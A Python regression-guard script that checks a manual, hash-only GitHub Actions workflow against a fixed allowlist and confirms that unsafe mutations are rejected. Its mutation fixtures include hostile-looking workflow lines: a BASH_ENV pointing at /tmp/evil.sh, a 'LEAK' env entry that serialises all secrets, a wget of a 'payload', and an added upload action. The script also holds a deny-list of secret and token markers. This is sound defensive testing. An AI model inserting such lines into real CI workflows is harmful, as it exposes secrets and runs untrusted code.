#!/usr/bin/env python3
"""Structural regression guard for the manual Oracle hash-only workflow.

Checks a fixed known workflow shape and representative unsafe mutations. This is
not a general YAML security proof or sandbox; it never dispatches the job,
fetches the archive, or accesses original game assets.
"""

from pathlib import Path
import re
import shlex
import sys

WORKFLOW = (
    Path(__file__).resolve().parents[2]
    / ".github"
    / "workflows"
    / "official-artifact-hash-bootstrap.yml"
)


class GuardError(Exception):
    pass


def fail(message: str) -> None:
    raise GuardError(message)


def require(pattern: str, text: str, description: str, flags: int = 0) -> re.Match[str]:
    match = re.search(pattern, text, flags)
    if match is None:
        fail(f"required workflow structure missing: {description}")
    return match


def extract_script(source: str) -> str:
    lines = source.splitlines()
    markers = [index for index, line in enumerate(lines) if line == "        run: |"]
    if len(markers) != 1:
        fail("expected exactly one literal shell run block")
    result: list[str] = []
    end_index = len(lines)
    for index, line in enumerate(lines[markers[0] + 1 :], markers[0] + 1):
        if not line.strip():
            result.append("")
        elif line.startswith("          "):
            result.append(line[10:])
        else:
            end_index = index
            break
    if any(line.strip() for line in lines[end_index:]):
        fail("unexpected YAML content follows the sole shell run block")
    return "\n".join(result).rstrip("\n")


def check_source(source: str) -> None:
    # Require the entire top-level event block to be manual and confirmation-gated.
    event_start = source.find("\non:\n")
    permissions_start = source.find("\npermissions:", event_start + 1)
    if event_start < 0 or permissions_start < 0:
        fail("could not locate the top-level event block")
    event_block = source[event_start + 1 : permissions_start].rstrip("\n")
    require(
        r'\Aon:\n  workflow_dispatch:\n    inputs:\n      confirm_download:\n'
        r'        description: "[^"\n]+"\n        type: boolean\n'
        r"        required: true\n        default: false\Z",
        event_block,
        "workflow_dispatch-only confirmation defaulting to false",
    )

    if source.count("permissions: {}") != 2:
        fail("expected empty top-level and job token permissions only")
    require(r"(?m)^permissions: \{\}$", source, "empty top-level permissions")
    require(
        r"(?m)^    if: github\.ref == 'refs/heads/main' && inputs\.confirm_download == true$",
        source,
        "main-ref and explicit-confirmation condition",
    )
    require(r"(?m)^    permissions: \{\}$", source, "empty job permissions")
    require(r"(?m)^    timeout-minutes: 20$", source, "bounded job timeout")
    require(r"(?m)^    runs-on: ubuntu-24\.04$", source, "GitHub-hosted runner selection")

    jobs_start = source.find("\njobs:\n")
    if jobs_start < 0:
        fail("jobs block missing")
    jobs_block = source[jobs_start + len("\njobs:\n") :]
    if re.findall(r"(?m)^  ([A-Za-z0-9_-]+):$", jobs_block) != ["hash-only"]:
        fail("expected exactly one hash-only job")
    if sum(line.startswith("      - ") for line in jobs_block.splitlines()) != 1:
        fail("expected exactly one step item, including anonymous run entries")
    if len(re.findall(r"(?m)^      - name:", jobs_block)) != 1:
        fail("expected exactly one named hash-only step")
    if re.search(r"(?m)^\s*uses:", source):
        fail("unexpected external Action dependency")
    for marker in (
        "secrets.",
        "github.token",
        "GITHUB_TOKEN",
        "vars.",
        "GITHUB_OUTPUT",
        "upload-artifact",
        "actions/cache",
        "YOSUGA_GAME_DIR",
    ):
        if marker in source:
            fail(f"unexpected workflow capability marker {marker!r}")

    script = extract_script(source)
    lines = source.splitlines()
    run_index = lines.index("        run: |")
    expected_header = [
        "name: Official artifact hash bootstrap (CI only)",
        "",
        "on:",
        "  workflow_dispatch:",
        "    inputs:",
        "      confirm_download:",
        '        description: "Confirm one-time download of the public EntisGLS 4.07.03 ZIP for hashing only"',
        "        type: boolean",
        "        required: true",
        "        default: false",
        "",
        "permissions: {}",
        "",
        "jobs:",
        "  hash-only:",
        "    if: github.ref == 'refs/heads/main' && inputs.confirm_download == true",
        "    runs-on: ubuntu-24.04",
        "    permissions: {}",
        "    timeout-minutes: 20",
        "    steps:",
        "      - name: Download and hash package (no extraction or execution)",
        "        shell: bash",
        "        env:",
        "          RUNNER_TEMP: ${{ runner.temp }}",
        "          COMMIT_SHA: ${{ github.sha }}",
        "          RUN_ID: ${{ github.run_id }}",
        "          RUN_ATTEMPT: ${{ github.run_attempt }}",
        "          REF_NAME: ${{ github.ref }}",
        "        run: |",
    ]
    if lines[: run_index + 1] != expected_header:
        fail("workflow YAML header/step/env structure differs from the reviewed allowlist")
    require(
        r"(?m)^readonly source_url='https://www\.entis\.jp/gls/bin/EntisGLS4\.07\.03\.zip'$",
        script,
        "fixed official HTTPS source URL",
    )
    require(r"(?m)^readonly max_bytes=4000000000$", script, "fixed accepted byte limit")
    require(
        r'(?m)^readonly archive="\$\{RUNNER_TEMP\}/EntisGLS4\.07\.03\.zip"$',
        script,
        "archive confined to runner temporary storage",
    )
    require(r'(?m)^ulimit -S -f "\$\(\(max_bytes / 1024\)\)"$', script, "soft per-file size limit")
    require(r'(?m)^ulimit -H -f "\$\(\(max_bytes / 1024\)\)"$', script, "hard per-file size limit")
    require(r"(?m)^trap 'rm -f -- \"\$archive\"' EXIT$", script, "temporary-file cleanup trap")

    normalized = script.replace("\\\n", " ")
    pipeline_suffix = ' 2>/dev/null | head -c "$((max_bytes + 1))" > "$archive"; then'
    curl_lines = [
        line.strip() for line in normalized.splitlines() if line.strip().startswith("if ! curl ")
    ]
    if len(curl_lines) != 1 or not curl_lines[0].endswith(pipeline_suffix):
        fail("expected one curl command piped through the max-plus-one stream limiter")
    curl_line = curl_lines[0]
    curl_command = curl_line[len("if ! ") : -len(pipeline_suffix)]
    expected_curl_args = [
        "curl",
        "--fail",
        "--silent",
        "--show-error",
        "--location",
        "--proto",
        "=https",
        "--proto-redir",
        "=https",
        "--max-redirs",
        "0",
        "--connect-timeout",
        "20",
        "--max-time",
        "900",
        "--max-filesize",
        "$max_bytes",
        "$source_url",
    ]
    try:
        curl_args = shlex.split(curl_command)
    except ValueError as error:
        fail(f"could not parse active curl arguments: {error}")
    if curl_args != expected_curl_args:
        fail("active curl options differ from the fixed HTTPS/no-redirect contract")

    summary_match = require(
        r'(?ms)^\{\n(?P<body>.*?)^\} >> "\$GITHUB_STEP_SUMMARY"$',
        normalized,
        "single summary-only metadata output block",
    )
    summary_lines = [line.strip() for line in summary_match.group("body").splitlines() if line.strip()]
    expected_summary_lines = [
        r"printf '%s\n' '## Official artifact hash bootstrap — hash only'",
        r"printf '%s\n\n' '> **Provisional TOFU:** the first-run digest is not publisher-authenticated and is not verified against an independent trusted checksum/signature.'",
        r"printf -- '- Source URL/version: `%s` (EntisGLS 4.07.03)\n' \"$source_url\"",
        r"printf -- '- Effective URL: `%s`\n' \"$effective_url\"",
        r"printf -- '- SHA-256: `%s`\n' \"$digest\"",
        r"printf -- '- Size: `%s` bytes\n' \"$bytes\"",
        r"printf -- '- Timestamp (UTC): `%s`\n' \"$timestamp\"",
        r"printf -- '- Commit: `%s`\n' \"$COMMIT_SHA\"",
        r"printf -- '- Run: `%s` (attempt `%s`, ref `%s`)\n' \"$RUN_ID\" \"$RUN_ATTEMPT\" \"$REF_NAME\"",
        r"printf '\n%s\n' 'The archive was only downloaded to runner temporary storage and hashed; it was not extracted, inspected, installed, built, launched, or executed. It is deleted on exit. This is not Oracle readiness or compatibility evidence.'",
    ]
    expected_summary_lines = [line.replace(r'\"', '"') for line in expected_summary_lines]
    if summary_lines != expected_summary_lines:
        fail("summary block differs from the reviewed metadata-only output allowlist")

    active_lines = [
        line.strip()
        for line in normalized.splitlines()
        if line.strip() and not line.lstrip().startswith("#")
    ]
    if active_lines.count(curl_line) != 1 or len(re.findall(r"\bcurl\b", "\n".join(active_lines))) != 1:
        fail("expected exactly one fixed curl invocation")
    summary_start = active_lines.index("{")
    summary_end = active_lines.index('} >> "$GITHUB_STEP_SUMMARY"')
    if summary_end <= summary_start:
        fail("summary redirection is malformed")
    active_lines[summary_start : summary_end + 1] = ["<summary-block>"]
    active_lines[active_lines.index(curl_line)] = "<curl-command>"
    expected_lines = [
        "set -euo pipefail",
        "readonly source_url='https://www.entis.jp/gls/bin/EntisGLS4.07.03.zip'",
        "readonly max_bytes=4000000000",
        'readonly archive="${RUNNER_TEMP}/EntisGLS4.07.03.zip"',
        "trap 'rm -f -- \"$archive\"' EXIT",
        'ulimit -S -f "$((max_bytes / 1024))"',
        'ulimit -H -f "$((max_bytes / 1024))"',
        "<curl-command>",
        "echo 'Hash-only download failed or exceeded the bounded archive-output limit (details suppressed).' >&2",
        "exit 1",
        "fi",
        'bytes="$(stat --format=\'%s\' -- "$archive")"',
        "if (( bytes <= 0 || bytes > max_bytes )); then",
        "echo 'Downloaded file size is outside the configured limit.' >&2",
        "exit 1",
        "fi",
        'effective_url="$source_url"',
        'digest="$(sha256sum -- "$archive" | cut -d \' \' -f 1)"',
        'timestamp="$(date -u \'+%Y-%m-%dT%H:%M:%SZ\')"',
        "<summary-block>",
    ]
    if active_lines != expected_lines:
        fail("active shell statements differ from the reviewed hash-only command allowlist")


def expect_rejected(label: str, source: str) -> None:
    try:
        check_source(source)
    except GuardError:
        return
    fail(f"guard accepted unsafe mutation: {label}")


def main() -> None:
    source = WORKFLOW.read_text(encoding="utf-8")
    try:
        check_source(source)
        mutations = [
            ("follow redirects", source.replace("--max-redirs 0", "--max-redirs 3", 1)),
            (
                "add an anonymous second step",
                source.replace("    steps:" + chr(10), "    steps:" + chr(10) + "      - run: curl https://example.invalid/archive.zip" + chr(10), 1),
            ),
            (
                "add a shell startup variable",
                source.replace(
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10),
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10) + "          BASH_ENV: /tmp/evil.sh" + chr(10),
                    1,
                ),
            ),
            (
                "add a secret serialization env expression",
                source.replace(
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10),
                    "          RUNNER_TEMP: ${{ runner.temp }}" + chr(10) + "          LEAK: ${{ toJSON(secrets) }}" + chr(10),
                    1,
                ),
            ),
            (
                "remove the stream sentinel byte",
                source.replace('head -c "$((max_bytes + 1))"', 'head -c "$max_bytes"', 1),
            ),
            (
                "disable the soft kernel file-size limit",
                source.replace('ulimit -S -f "$((max_bytes / 1024))"', "ulimit -S -f unlimited", 1),
            ),
            (
                "disable the hard kernel file-size limit",
                source.replace('ulimit -H -f "$((max_bytes / 1024))"', "ulimit -H -f unlimited", 1),
            ),
            ("select a self-hosted runner", source.replace("runs-on: ubuntu-24.04", "runs-on: self-hosted", 1)),
            (
                "remove curl's known-size early limit",
                source.replace('--max-filesize "$max_bytes"', "--max-filesize unlimited", 1),
            ),
            (
                "add another network command",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          wget https://example.invalid/payload\n", 1),
            ),
            (
                "expose a secret expression",
                source.replace("RUNNER_TEMP: ${{ runner.temp }}", "RUNNER_TEMP: ${{ secrets.EXAMPLE }}", 1),
            ),
            (
                "add an upload action",
                source.replace(
                    "        shell: bash\n",
                    "        uses: actions/upload-artifact@v4\n        shell: bash\n",
                    1,
                ),
            ),
            (
                "launch a runtime",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          godot --headless\n", 1),
            ),
            (
                "read a game asset",
                source.replace("          set -euo pipefail\n", "          set -euo pipefail\n          cat yosuga.csx\n", 1),
            ),
            ("add a push trigger", source.replace("  workflow_dispatch:\n", "  push:\n  workflow_dispatch:\n", 1)),
        ]
        for label, mutant in mutations:
            if mutant == source:
                fail(f"mutation fixture did not apply: {label}")
            expect_rejected(label, mutant)
    except GuardError as error:
        print(f"FAIL Oracle hash-bootstrap guard: {error}", file=sys.stderr)
        raise SystemExit(1) from error
    print(f"PASS Oracle hash-bootstrap structure and {len(mutations)} mutation guards")


if __name__ == "__main__":
    main()
